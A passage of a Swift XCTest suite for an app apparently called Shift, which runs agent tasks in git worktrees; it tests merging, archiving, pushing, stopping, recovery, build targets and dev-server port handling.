        model.sendPrompt(taskID: id, text: "Queued")
        await model.flush()
        XCTAssertEqual(store.state.tasks.first?.prompts.last?.isPending, true)
        var saved = store.state.tasks[0]
        saved.status = .working
        git.existingBranches.insert(saved.branch)
        await relaunch(with: saved)
        XCTAssertEqual(model.task(id)?.prompts.map(\.text), ["Do the thing"])
    }

    func testPromptSentWhileTheRunIsSettlingIsNotLost() async {
        git.canMergeGate = Gate()
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("the run to reach the merge check") { self.git.canMergeGate?.waiting == 1 }

        model.sendPrompt(taskID: id, text: "One more thing")
        git.canMergeGate?.open()

        await waitFor("the second turn") { self.agent.requests.count == 2 }
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests[1].prompt, "Do it\n\nOne more thing")
    }

    // MARK: Merge

    func testMergeCleansUp() async {
        let id = await createCompletedTask()
        await model.merge(taskID: id)
        await model.flush()

        let task = model.task(id)!
        XCTAssertEqual(task.status, .merged)
        XCTAssertNotNil(task.mergedAt)
        XCTAssertNil(task.port)
        XCTAssertNil(task.serverPID)
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertEqual(git.calls.suffix(3), ["commit 3001", "merge shift/3001 into main", "remove shift/3001"])
        XCTAssertEqual(store.state.tasks.first?.status, .merged)
        XCTAssertEqual(notifier.badges.last, 0)
        XCTAssertNil(model.lastError)
    }

    func testArchiveClosesATaskWithNoChangesKeepingItsRecord() async {
        let id = await createCompletedTask()
        let prompts = model.task(id)!.prompts
        await model.archive(taskID: id)
        await model.flush()

        let task = model.task(id)!
        XCTAssertEqual(task.status, .archived)
        XCTAssertNotNil(task.mergedAt)
        XCTAssertNil(task.port)
        XCTAssertEqual(task.prompts, prompts)
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertEqual(git.calls.last, "remove shift/3001")
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("merge") || $0.hasPrefix("push") })
        XCTAssertNotNil(store.logs[id])
        XCTAssertEqual(store.state.tasks.first?.status, .archived)
        XCTAssertNil(model.lastError)
        XCTAssertEqual(Project.summary(of: model.tasks(in: project.id)), "No tasks")
    }

    func testClosingOrDeletingATaskRemovesItsBuildData() async throws {
        let builds = temp.appendingPathComponent("builds")
        let first = await createCompletedTask()
        let firstData = ShiftPaths.build(taskID: first, root: builds)
        try FileManager.default.createDirectory(at: firstData.appendingPathComponent("node_modules"), withIntermediateDirectories: true)
        await model.archive(taskID: first)
        XCTAssertFalse(FileManager.default.fileExists(atPath: firstData.path))
        XCTAssertNil(model.lastError)

        // Already closed: deleting it skips the rest of the clean up but still removes data a later build made.
        try FileManager.default.createDirectory(at: firstData, withIntermediateDirectories: true)
        await model.delete(taskID: first)
        XCTAssertFalse(FileManager.default.fileExists(atPath: firstData.path))

        // No data at all is fine.
        let second = await createCompletedTask()
        await model.delete(taskID: second)
        XCTAssertNil(model.task(second))
        XCTAssertNil(model.lastError)
    }

    func testArchiveKeepsTheWorkOfATaskWithChangesOnItsBranch() async {
        let id = await createCompletedTask()
        git.pendingChanges = DiffSummary(files: [FileChange(path: "a.txt", kind: .modified)])
        await model.archive(taskID: id)
        XCTAssertEqual(status(id), .archived)
        XCTAssertTrue(git.existingBranches.contains("shift/\(id)"))
        XCTAssertEqual(git.calls.suffix(2), ["commit \(id)", "remove \(id)"])
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("merge") || $0.hasPrefix("push") })
        XCTAssertNil(model.lastError)
    }

    // MARK: Base branches

    func testTaskKeepsItsBaseWhenTheProjectDefaultChanges() async {
        git.branchList = ["main", "develop"]
        let id = await createCompletedTask()
        project.baseBranch = "develop"
        model.updateProject(project)
        await model.merge(taskID: id)
        XCTAssertTrue(git.calls.contains("merge shift/\(id) into main"))
    }

    func testChangeBaseMovesTheWorkAndMergesThere() async {
        git.branchList = ["main", "develop"]
        let id = await createCompletedTask()
        let folder = model.task(id)!.worktreeURL.lastPathComponent
        await model.changeBase(taskID: id, to: "develop")
        XCTAssertTrue(git.calls.contains("rebase \(folder) from main onto develop"))
        XCTAssertEqual(model.task(id)?.baseBranch, "develop")
        XCTAssertEqual(status(id), .completed)
        await model.merge(taskID: id)
        XCTAssertTrue(git.calls.contains("merge shift/\(id) into develop"))
    }

    func testChangeBaseConflictGoesToTheAgent() async {
        git.branchList = ["main", "develop"]
        git.rebaseClean = false
        let id = await createCompletedTask()
        await model.changeBase(taskID: id, to: "develop")
        XCTAssertEqual(model.task(id)?.baseBranch, "develop")
        XCTAssertEqual(model.task(id)?.isResolvingConflict, true)
        await waitForStatus(id, .completed)
    }

    func testSyncBaseConflictWaitsForTheUserThenGoesToTheAgent() async {
        git.mergeBaseClean = false
        let id = await createCompletedTask()
        let conflicts = await model.syncBase(taskID: id)
        XCTAssertTrue(git.calls.contains { $0.hasPrefix("merge main into") })
        XCTAssertFalse(conflicts.isEmpty)
        XCTAssertEqual(status(id), .completed, "nothing changes until the user picks")
        model.fixSyncConflict(taskID: id)
        XCTAssertEqual(model.task(id)?.isResolvingConflict, true)
        await waitForStatus(id, .completed)
    }

    func testMergeKeepsABranchWhoseWorkIsNotInBase() async {
        let id = await createCompletedTask()
        git.contained = false
        await model.merge(taskID: id)
        XCTAssertEqual(status(id), .merged)
        XCTAssertTrue(git.existingBranches.contains("shift/\(id)"))
        XCTAssertNotNil(model.lastError)
    }

    func testMergeIntoAMissingBaseExplains() async {
        git.branchList = ["main", "develop"]
        let id = await createCompletedTask()
        git.branchList = ["develop"]
        await model.merge(taskID: id)
        XCTAssertEqual(status(id), .completed)
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("merge") })
        XCTAssertEqual(model.lastError?.contains("main no longer exists"), true)
    }

    func testPushCoversEveryBase() async {
        git.branchList = ["main", "develop"]
        _ = await createCompletedTask()
        project.baseBranch = "develop"
        model.updateProject(project)
        _ = await createCompletedTask()
        git.unpushed = 1
        await model.refreshPushState(projectID: project.id)
        XCTAssertEqual(model.pushStates[project.id], .init(remote: "origin", unpushed: 2, branches: ["develop", "main"]))
        await model.push(projectID: project.id)
        XCTAssertTrue(git.calls.contains("push develop to origin"))
        XCTAssertTrue(git.calls.contains("push main to origin"))
    }

    // MARK: Push

    func testPushStateFollowsTheRemote() async {
        git.remoteName = nil
        await model.refreshPushState(projectID: project.id)
        XCTAssertNil(model.pushStates[project.id])

        git.remoteName = "origin"
        git.unpushed = 2
        await model.refreshPushState(projectID: project.id)
        XCTAssertEqual(model.pushStates[project.id], .init(remote: "origin", unpushed: 2, branches: ["main"]))
    }

    func testCompletedTaskPushesItsBranchWhenTheProjectSaysSo() async {
        let first = await createCompletedTask()
        XCTAssertFalse(git.calls.contains("push shift/\(first) to origin"))

        project.pushTaskBranches = true
        model.updateProject(project)
        let second = await createCompletedTask()
        await waitFor("the branch push") { self.git.calls.contains("push shift/\(second) to origin") }
        XCTAssertNil(model.lastError)
    }

    func testMergeRefreshesPushState() async {
        let id = await createCompletedTask()
        git.unpushed = 1
        await model.merge(taskID: id)
        XCTAssertEqual(model.pushStates[project.id]?.unpushed, 1)
    }

    func testPushShowsProgressThenNothingToPush() async {
        git.unpushed = 3
        await model.refreshPushState(projectID: project.id)
        let gate = Gate()
        git.pushGate = gate
        let push = Task { await model.push(projectID: project.id) }
        await waitFor("the push to start") { gate.waiting == 1 }
        XCTAssertEqual(model.pushStates[project.id]?.isPushing, true)
        // A refresh while pushing must not clear the spinner.
        await model.refreshPushState(projectID: project.id)
        XCTAssertEqual(model.pushStates[project.id]?.isPushing, true)
        gate.open()
        await push.value
        XCTAssertEqual(model.pushStates[project.id], .init(remote: "origin", unpushed: 0))
        XCTAssertEqual(git.calls.last, "push main to origin")
        XCTAssertNil(model.lastError)

        // Nothing to push: nothing happens.
        await model.push(projectID: project.id)
        XCTAssertEqual(git.calls.filter { $0.hasPrefix("push") }.count, 1)
    }

    func testPushFailureIsReportedAndKeepsTheCount() async {
        git.unpushed = 2
        await model.refreshPushState(projectID: project.id)
        git.pushError = MockError("Couldn't sign in to github.com. Check your Git credentials.")
        await model.push(projectID: project.id)
        XCTAssertEqual(model.lastError, "Couldn't sign in to github.com. Check your Git credentials.")
        XCTAssertEqual(model.pushStates[project.id], .init(remote: "origin", unpushed: 2, branches: ["main"]))
    }

    func testMergeConflictThenResolveCompletes() async {
        let id = await createCompletedTask()
        git.mergeResult = .conflict
        await model.merge(taskID: id)
        XCTAssertEqual(status(id), .conflict)
        XCTAssertEqual(servers.running[id], model.task(id)?.serverPID)
        XCTAssertTrue(git.existingBranches.contains("shift/3001"))

        model.resolveConflict(taskID: id)
        XCTAssertEqual(status(id), .working)
        XCTAssertEqual(model.task(id)?.isResolvingConflict, true)

        await waitForStatus(id, .completed)
        XCTAssertEqual(model.task(id)?.isResolvingConflict, false)
        XCTAssertEqual(agent.requests.count, 2)
        XCTAssertTrue(agent.requests[1].prompt.contains("Merge `main` into this branch"))
        XCTAssertEqual(model.task(id)?.prompts.count, 1)
    }

    func testResolveThatStillConflictsBlocks() async {
        git.canMerge = false
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .conflict)

        model.resolveConflict(taskID: id)
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "The conflict with main could not be resolved.")
        XCTAssertEqual(model.task(id)?.isResolvingConflict, false)
    }

    func testResolveWhereAgentFailsBlocks() async {
        git.canMerge = false
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .conflict)

        agent.scripts = [[.emit(.finished(.blocked(reason: "Tests fail")))]]
        model.resolveConflict(taskID: id)
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "Tests fail")
    }

    func testMergeFailureLeavesStatusAndReportsError() async {
        let id = await createCompletedTask()
        await model.restartServer(taskID: id)
        git.mergeError = MockError("base has uncommitted changes")
        await model.merge(taskID: id)

        XCTAssertEqual(status(id), .completed)
        XCTAssertEqual(model.lastError, "Could not merge Do the thing: base has uncommitted changes")
        XCTAssertNotNil(servers.running[id])
        XCTAssertTrue(git.existingBranches.contains("shift/3001"))
    }

    func testMergeWhileAgentIsRunningStopsItAndCleansUp() async {
        let (id, gate) = await createPausedTask()
        await model.merge(taskID: id)
        XCTAssertEqual(status(id), .merged)
        await waitFor("the agent to be terminated") { self.agent.terminated == 1 }

        gate.open()
        await model.flush()
        XCTAssertEqual(status(id), .merged)
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertTrue(notifier.notifications.isEmpty)
    }

    func testFailedMergeWhileAgentWasRunningDoesNotLeaveItWorking() async {
        let (id, _) = await createPausedTask()
        git.mergeError = MockError("nope")
        await model.merge(taskID: id)
        XCTAssertEqual(status(id), .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "Stopped")
        XCTAssertNotNil(model.lastError)
    }

    // MARK: Stop

    func testStopBlocksAndLateEventsAreIgnored() async {
        let (id, gate) = await createPausedTask()
        model.sendPrompt(taskID: id, text: "Queued, then abandoned")
        model.stop(taskID: id)

        XCTAssertEqual(status(id), .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "Stopped")
        XCTAssertNil(model.task(id)?.activity)
        XCTAssertEqual(model.task(id)?.prompts.map(\.text), ["Do the thing"], "never sent, so not in the history")

        await waitFor("the agent to be terminated") { self.agent.terminated == 1 }
        gate.open()
        await model.flush()
        XCTAssertEqual(status(id), .blocked)
        XCTAssertEqual(agent.requests.count, 1)
        XCTAssertTrue(notifier.notifications.isEmpty)
        XCTAssertEqual(store.state.tasks.first?.status, .blocked)
        // Stopping keeps the task's resources: it can be restarted.
        XCTAssertTrue(git.existingBranches.contains("shift/\(id)"))
    }

    func testStoppedTaskRestartsWithAPrompt() async {
        let (id, _) = await createPausedTask()
        model.stop(taskID: id)
        model.sendPrompt(taskID: id, text: "Carry on")
        XCTAssertEqual(status(id), .working)
        XCTAssertNil(model.task(id)?.blockedReason)

        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests.count, 2)
        XCTAssertEqual(agent.requests[1].sessionID, "s1")
        XCTAssertEqual(agent.requests[1].prompt, "Carry on")
    }

    func testStopWhileSettlingIsNotOverwrittenByTheLateResult() async {
        git.canMergeGate = Gate()
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("the run to reach the merge check") { self.git.canMergeGate?.waiting == 1 }

        model.stop(taskID: id)
        git.canMergeGate?.open()
        git.canMergeGate = nil
        let second = Gate()
        agent.scripts = [[.pause(second)]]
        // A restart waits for the stopped run to be completely gone, so once this one has
        // finished, anything the old run was going to write has had its chance.
        model.sendPrompt(taskID: id, text: "Again")
        await waitFor("the second run") { second.waiting == 1 }
        model.stop(taskID: id)
        await model.flush()

        XCTAssertEqual(status(id), .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "Stopped")
        XCTAssertNil(model.task(id)?.summary)
        XCTAssertTrue(notifier.notifications.isEmpty)
    }

    func testStopDuringSetupRollsBackAndRestartSetsUpAgain() async {
        let gate = Gate()
        git.createGate = gate
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("worktree creation to start") { gate.waiting == 1 }

        model.stop(taskID: id)
        git.createGate = nil
        gate.open()
        model.sendPrompt(taskID: id, text: "Go on")
        await waitForStatus(id, .completed)

        XCTAssertEqual(git.calls, ["create shift/3001 from main", "remove shift/3001",
                                   "create shift/3001 from main", "commit 3001"])
        XCTAssertEqual(agent.requests.map(\.prompt), ["Do it\n\nGo on"])
        XCTAssertNotNil(model.task(id)?.port)
    }

    // MARK: Delete

    func testDeleteReleasesEverything() async {
        let id = await createCompletedTask()
        await model.delete(taskID: id)
        await model.flush()

        XCTAssertNil(model.task(id))
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertEqual(git.calls.last, "remove shift/3001")
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("merge") })
        XCTAssertNil(store.logs[id])
        XCTAssertTrue(store.state.tasks.isEmpty)
        XCTAssertEqual(notifier.badges.last, 0)
    }

    func testDeleteWhileAgentIsRunning() async {
        let (id, gate) = await createPausedTask()
        await model.delete(taskID: id)
        XCTAssertNil(model.task(id))
        await waitFor("the agent to be terminated") { self.agent.terminated == 1 }

        gate.open()
        await model.flush()
        XCTAssertTrue(model.tasks.isEmpty)
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertTrue(notifier.notifications.isEmpty)
    }

    func testDeleteDuringSetupDoesNotLeakTheWorktree() async {
        let gate = Gate()
        git.createGate = gate
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("worktree creation to start") { gate.waiting == 1 }

        let deletion = Task { await self.model.delete(taskID: id) }
        await waitFor("the delete to cancel the run") { gate.cancellations == 1 }
        gate.open()
        await deletion.value

        XCTAssertNil(model.task(id))
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertEqual(git.calls.first, "create shift/3001 from main")
        XCTAssertEqual(git.calls.last, "remove shift/3001")
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertTrue(agent.requests.isEmpty)
    }

    // MARK: Recovery

    func testRecoveryInterruptedWorkBecomesBlockedAndKeepsSession() async {
        git.existingBranches = ["shift/2001"]
        await relaunch(with: savedTask(2001, status: .working, serverPID: 77))

        let task = model.task(2001)!
        XCTAssertEqual(task.status, .blocked)
        XCTAssertEqual(task.blockedReason, "Interrupted when Shift quit.")
        XCTAssertEqual(task.sessionID, "s9")
        XCTAssertEqual(servers.stoppedOrphans, [77])
        XCTAssertTrue(servers.starts.isEmpty, "Started once the task is opened")
        XCTAssertNil(task.serverPID)
        XCTAssertEqual(store.state.tasks, model.tasks)
        XCTAssertEqual(notifier.badges.last, 1)

        model.sendPrompt(taskID: 2001, text: "Continue")
        await waitForStatus(2001, .completed)
        XCTAssertTrue(servers.starts.isEmpty, "The agent's run doesn't start it either")
        XCTAssertNil(model.task(2001)?.serverPID)
        XCTAssertEqual(agent.requests.first?.sessionID, "s9")
        XCTAssertEqual(agent.requests.first?.prompt, "Continue")
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("create") })
    }

    // MARK: Server without a server command

    func useNoServerCommand() {
        project.serverCommand = ""
        model.updateProject(project)
    }

    func testElectronProjectRunsTheAppOnDemandInItsOwnHome() async throws {
        project.type = .electronApp
        project.buildCommand = "pnpm run dev"
        model.updateProject(project)
        let id = await createCompletedTask()
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertNil(model.task(id)?.port)

        try FileManager.default.createDirectory(atPath: model.task(id)!.worktreePath, withIntermediateDirectories: true)
        await model.runApp(taskID: id, target: project.targets[0].id)
        let command = try XCTUnwrap(servers.starts.last?.command)
        XCTAssertTrue(command.hasPrefix("export CFFIXED_USER_HOME=\"\(ShiftPaths.build(taskID: id).path)\";"))
        XCTAssertTrue(command.hasSuffix("; pnpm run dev"))
        XCTAssertNotNil(model.task(id)?.serverPID)

        // A settings change keeps the app open; stopping it closes it.
        model.updateProject(project)
        XCTAssertNotNil(model.task(id)?.serverPID)
        await model.stopApp(taskID: id)
        XCTAssertNil(model.task(id)?.serverPID)
    }

    func testAppProjectBuildsInsteadOfRunningAServer() async {
        project.buildCommand = "scripts/build.sh"
        model.updateProject(project)
        let id = await createCompletedTask()
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertNil(model.task(id)?.port)

        let app = temp.appendingPathComponent("Spot.app")
        try? FileManager.default.createDirectory(at: app, withIntermediateDirectories: true)
        servers.runResult = CommandResult(exitCode: 0, output: "Compiling…\n\(app.path)\n")
        let target = project.targets[0].id
        let built = await model.build(taskID: id, target: target)
        XCTAssertEqual(built?.path, app.path)
        XCTAssertEqual(model.buildState(taskID: id, target: target), .succeeded(app: built))
        XCTAssertEqual(servers.runs.last?.command, "scripts/build.sh")
        XCTAssertEqual(servers.runs.last?.environment["SHIFT_TASK"], String(id))

        servers.runResult = CommandResult(exitCode: 65, output: "error: nope\n")
        let failed = await model.build(taskID: id, target: target)
        XCTAssertNil(failed)
        XCTAssertEqual(model.buildState(taskID: id, target: target), .failed("Build failed (exit code 65)."))
        XCTAssertTrue(model.buildLog(taskID: id, target: target).hasSuffix("error: nope\n"))
    }

    func testBaseBranchBuildsInTheProjectFolder() async throws {
        project.buildCommand = "scripts/build.sh"
        model.updateProject(project)
        let app = temp.appendingPathComponent("Spot.app")
        try FileManager.default.createDirectory(at: app, withIntermediateDirectories: true)
        servers.runResult = CommandResult(exitCode: 0, output: app.path + "\n")
        let target = project.targets[0].id
        let built = await model.buildBase(projectID: project.id, target: target)
        XCTAssertEqual(built?.path, app.path)
        XCTAssertEqual(servers.runs.last?.directory, project.repoURL.path)
        XCTAssertNil(servers.runs.last?.environment["SHIFT_TASK"])
        let id = model.baseBuildID(projectID: project.id)
        XCTAssertLessThan(id, 0)
        XCTAssertEqual(model.buildState(taskID: id, target: target), .succeeded(app: built))

        servers.runResult = CommandResult(exitCode: 65, output: "error: nope\n")
        let failed = await model.buildBase(projectID: project.id, target: target)
        XCTAssertNil(failed)
        XCTAssertTrue(model.lastError?.hasSuffix("error: nope") == true)
    }

    func testNativeAppWithoutABuildCommandDetectsItWhenBuilding() async throws {
        project.type = .nativeApp
        project.serverCommand = ""
        model.updateProject(project)
        await waitFor("the base server to stop") { self.model.basePorts[self.project.id] == nil }
        let id = await createCompletedTask()
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertNil(model.task(id)?.port)

        let target = project.targets[0].id
        let nothing = await model.build(taskID: id, target: target)
        XCTAssertNil(nothing)
        XCTAssertEqual(model.buildState(taskID: id, target: target), .failed("Nothing to build yet. Add a build command in the project's settings."))
        XCTAssertTrue(servers.runs.isEmpty)

        // The agent added a build script to the task.
        let worktree = try XCTUnwrap(model.task(id)).worktreeURL
        let script = worktree.appendingPathComponent("scripts/build.sh")
        try FileManager.default.createDirectory(at: script.deletingLastPathComponent(), withIntermediateDirectories: true)
        XCTAssertTrue(FileManager.default.createFile(atPath: script.path, contents: nil, attributes: [.posixPermissions: 0o755]))
        _ = await model.build(taskID: id, target: target)
        XCTAssertEqual(servers.runs.last?.command, "scripts/build.sh")
    }

    private func useTargets(_ targets: [BuildTarget]) {
        project.buildTargets = targets
        model.updateProject(project)
    }

    func testEachTargetHasItsOwnBuildStateAndLog() async throws {
        let mac = BuildTarget(name: "Mac", command: "make mac"), iOS = BuildTarget(name: "iOS", command: "make ios", kind: .script)
        useTargets([mac, iOS])
        let id = await createCompletedTask()
        try FileManager.default.createDirectory(atPath: model.task(id)!.worktreePath, withIntermediateDirectories: true)

        let gate = Gate()
        servers.runGate = gate
        servers.runResult = CommandResult(exitCode: 65, output: "error: mac\n")
        let building = Task { await model.build(taskID: id, target: mac.id) }
        await waitFor("the Mac build to start") { self.servers.runs.count == 1 }
        XCTAssertEqual(servers.runs.last?.environment["SHIFT_TARGET"], "Mac")
        XCTAssertEqual(model.buildState(taskID: id, target: mac.id), .building)
        XCTAssertNil(model.buildState(taskID: id, target: iOS.id))

        // Only one at a time per target, but the other target can start.
        _ = await model.build(taskID: id, target: mac.id)
        XCTAssertEqual(servers.runs.count, 1)
        let other = Task { await model.build(taskID: id, target: iOS.id) }
        await waitFor("the other build to start") { self.servers.runs.count == 2 }
        XCTAssertEqual(servers.runs.last?.environment["SHIFT_TARGET"], "iOS")
        XCTAssertEqual(model.buildState(taskID: id, target: iOS.id), .building)

        gate.open()
        _ = await building.value
        _ = await other.value
        XCTAssertEqual(model.buildState(taskID: id, target: mac.id), .failed("Build failed (exit code 65)."))
        XCTAssertTrue(model.buildLog(taskID: id, target: mac.id).hasPrefix("$ make mac\n"))
        XCTAssertTrue(model.buildLog(taskID: id, target: iOS.id).hasPrefix("$ make ios\n"))
        XCTAssertEqual(model.task(id)?.lastBuiltTargetID, iOS.id)
    }

    func testAScriptTargetOpensNothing() async throws {
        let script = BuildTarget(name: "Lint", command: "make lint", kind: .script)
        useTargets([script])
        let id = await createCompletedTask()
        try FileManager.default.createDirectory(atPath: model.task(id)!.worktreePath, withIntermediateDirectories: true)
        let app = temp.appendingPathComponent("Spot.app")
        try FileManager.default.createDirectory(at: app, withIntermediateDirectories: true)
        servers.runResult = CommandResult(exitCode: 0, output: app.path)
        let opened = await model.build(taskID: id, target: script.id)
        XCTAssertNil(opened)
        XCTAssertEqual(model.buildState(taskID: id, target: script.id), .succeeded(app: nil))
    }

    func testIOSBuildRunsOnTheSimulatorWithItsOwnHome() async throws {
        let iOS = BuildTarget(name: "iOS", command: "make ios", kind: .iOSSimulator)
        useTargets([iOS])
        let id = await createCompletedTask()
        try FileManager.default.createDirectory(atPath: model.task(id)!.worktreePath, withIntermediateDirectories: true)

        // No .app printed: nothing to run.
        servers.runResult = CommandResult(exitCode: 0, output: "done\n")
        _ = await model.build(taskID: id, target: iOS.id)
        XCTAssertTrue(simulators.runs.isEmpty)
        guard case .failed = model.buildState(taskID: id, target: iOS.id) else { return XCTFail("should have failed") }

        let app = temp.appendingPathComponent("Spot.app")
        try FileManager.default.createDirectory(at: app, withIntermediateDirectories: true)
        servers.runResult = CommandResult(exitCode: 0, output: app.path + "\n")
        // The view opens what's returned: an iOS app is not for it to open.
        let opened = await model.build(taskID: id, target: iOS.id)
        XCTAssertNil(opened)
        XCTAssertEqual(simulators.runs, [.init(app: URL(fileURLWithPath: app.path), environment: ["SIMCTL_CHILD_SHIFT_HOME": ShiftPaths.build(taskID: id).path])])
        XCTAssertEqual(model.buildState(taskID: id, target: iOS.id), .succeeded(app: URL(fileURLWithPath: app.path)))

        simulators.error = MockError("Unable to boot\nmore detail")
        _ = await model.build(taskID: id, target: iOS.id)
        XCTAssertEqual(model.buildState(taskID: id, target: iOS.id), .failed("Could not run on the simulator: Unable to boot"))
        XCTAssertTrue(model.buildLog(taskID: id, target: iOS.id).hasSuffix("Unable to boot\nmore detail"))
    }

    func testSuggestedTargetFollowsTheChangesThenTheLastBuild() async throws {
        let mac = BuildTarget(name: "Mac", command: "make mac", paths: ["App/"])
        let iOS = BuildTarget(name: "iOS", command: "make ios", kind: .script, paths: ["iOS/", "Shared"])
        useTargets([mac, iOS])
        let id = await createCompletedTask()
        try FileManager.default.createDirectory(atPath: model.task(id)!.worktreePath, withIntermediateDirectories: true)

        var suggested = await model.suggestedTarget(taskID: id)
        XCTAssertEqual(suggested?.name, "Mac", "nothing to go on: the first")

        _ = await model.build(taskID: id, target: iOS.id)
        suggested = await model.suggestedTarget(taskID: id)
        XCTAssertEqual(suggested?.name, "iOS", "no matching changes: the last built")

        _ = await model.build(taskID: id, target: mac.id)
        git.pendingChanges = DiffSummary(files: [
            FileChange(path: "iOS/A.swift", kind: .modified, additions: 1, deletions: 0),
            FileChange(path: "Shared/B.swift", kind: .modified, additions: 1, deletions: 0),
            FileChange(path: "App/C.swift", kind: .modified, additions: 1, deletions: 0)])
        suggested = await model.suggestedTarget(taskID: id)
        XCTAssertEqual(suggested?.name, "iOS", "the most changed files, over the last built")
    }

    func testRemovingTheRunningTargetStopsIt() async throws {
        project.type = .electronApp
        let run = BuildTarget(name: "Dev", command: "pnpm dev", kind: .run), lint = BuildTarget(name: "Lint", command: "x", kind: .script)
        useTargets([run, lint])
        let id = await createCompletedTask()
        try FileManager.default.createDirectory(atPath: model.task(id)!.worktreePath, withIntermediateDirectories: true)
        await model.runApp(taskID: id, target: run.id)
        XCTAssertEqual(model.runningTargets[id], run.id)
        XCTAssertTrue(servers.starts.last?.command.contains("export SHIFT_TARGET='Dev'; pnpm dev") == true)
        useTargets([lint])
        await waitFor("the app to stop") { self.model.runningTargets[id] == nil }
        XCTAssertNil(model.task(id)?.serverPID)
    }

    func testBaseServerStartsOnlyWhenOpenedAndComesBack() async {
        // Neither launching nor adding a project runs its server command.
        await relaunch(with: savedTask(7, status: .merged))
        XCTAssertTrue(servers.baseStarts.isEmpty)
        // Changing the command of a server that is not running does not start it either.
        var edited = project!
        edited.serverCommand = "pnpm dev --port $PORT"
        model.updateProject(edited)
        await Task.yield()
        XCTAssertTrue(servers.baseStarts.isEmpty)
        model.updateProject(project)

        model.baseServerPoll = .milliseconds(1)
        async let first = model.baseServerURL(projectID: project.id)
        await waitFor("the base server to start") { self.servers.baseStarts.count == 1 }
        XCTAssertEqual(servers.baseStarts, [.init(taskID: -1, command: "pnpm dev", port: 3000)])
        ports.taken = [3000]
        _ = await first
        ports.taken = []
        servers.crash(taskID: -1)
        // Opened only once the restarted server answers on its port.
        async let opened = model.baseServerURL(projectID: project.id)
        await waitFor("the base server to restart") { self.servers.baseStarts.count == 2 && self.model.openingBase == [self.project.id] }
        ports.taken = [3000]
        let url = await opened
        XCTAssertEqual(url, URL(string: "http://localhost:3000"))
        XCTAssertEqual(model.openingBase, [])
        // Running and answering: opened right away.
        let again = await model.baseServerURL(projectID: project.id)
        XCTAssertEqual(again, url)
        XCTAssertEqual(servers.baseStarts.count, 2)

        // Quit without serving (Next.js, with a dev server already on the folder): opens the one its output names.
        servers.crash(taskID: -1)
        servers.exitOnStart = true
        ports.taken = [3000, 3005]
        servers.logs[-1] = "- Local: http://localhost:3001\nYou can access the existing server at http://localhost:3005,"
        let existing = await model.baseServerURL(projectID: project.id)
        XCTAssertEqual(existing, URL(string: "http://localhost:3005"))
        XCTAssertNil(model.lastError)
        // Nothing to open: says so.
        servers.logs[-1] = "npm: command not found"
        let none = await model.baseServerURL(projectID: project.id)
        XCTAssertNil(none)
        XCTAssertEqual(model.lastError?.hasPrefix("The server for Spot did not start on port 3001."), true)
        servers.exitOnStart = false
        ports.taken = []

        var app = project!
        app.buildCommand = "scripts/build.sh"
        model.updateProject(app)
        await waitFor("the base server to stop") { self.model.basePorts[self.project.id] == nil }
        XCTAssertTrue(servers.baseRunning.isEmpty)
    }

    func testATaskServerThatLosesItsPortMovesToAFreeOne() async throws {
        model.baseServerPoll = .milliseconds(1)
        let id = await createCompletedTask()
        await model.restartServer(taskID: id)
        let port = try XCTUnwrap(model.task(id)?.port)
        let starts = servers.starts.count

        // Something else took the port while the server was getting to it.
        ports.taken = [port]
        servers.logs[id] = "Error: listen EADDRINUSE: address already in use :::\(port)"
        servers.crash(taskID: id)
        await waitFor("the server to move") { self.model.task(id)?.port == port + 1 }
        XCTAssertEqual(servers.starts.last, .init(taskID: id, command: servers.starts[starts - 1].command, port: port + 1))
        XCTAssertEqual(servers.starts.count, starts + 1)

        // Dying of anything else stays dead, as before.
        servers.logs[id] = "SyntaxError"
        servers.crash(taskID: id)
        try await Task.sleep(for: .milliseconds(50))
        XCTAssertEqual(servers.starts.count, starts + 1)
    }

    func testABaseServerThatLosesItsPortTriesOthersThenGivesUp() async {
        model.baseServerPoll = .milliseconds(1)
        servers.exitOnStart = true
        servers.logs[-1] = "OSError: [Errno 48] Address already in use"
        ports.taken = [3000]
        let url = await model.baseServerURL(projectID: project.id)
        XCTAssertNil(url)
        XCTAssertEqual(servers.baseStarts.count, 6)
        XCTAssertEqual(servers.baseStarts.first?.port, 3001)
    }

    func testOpeningABaseServerWhoseFolderIsGoneSaysSo() async {
        var gone = project!
        gone.repoPath = "/nonexistent/spot"
        model.updateProject(gone)
        let url = await model.baseServerURL(projectID: project.id)
        XCTAssertNil(url)
        XCTAssertTrue(servers.baseStarts.isEmpty)
        XCTAssertEqual(model.lastError, "The folder for Spot no longer exists: /nonexistent/spot")
    }

    func testBecomingAnAppReleasesTaskPorts() async {
        let id = await createCompletedTask()
        XCTAssertNotNil(model.task(id)?.port)
        project.buildCommand = "scripts/build.sh"
        model.updateProject(project)
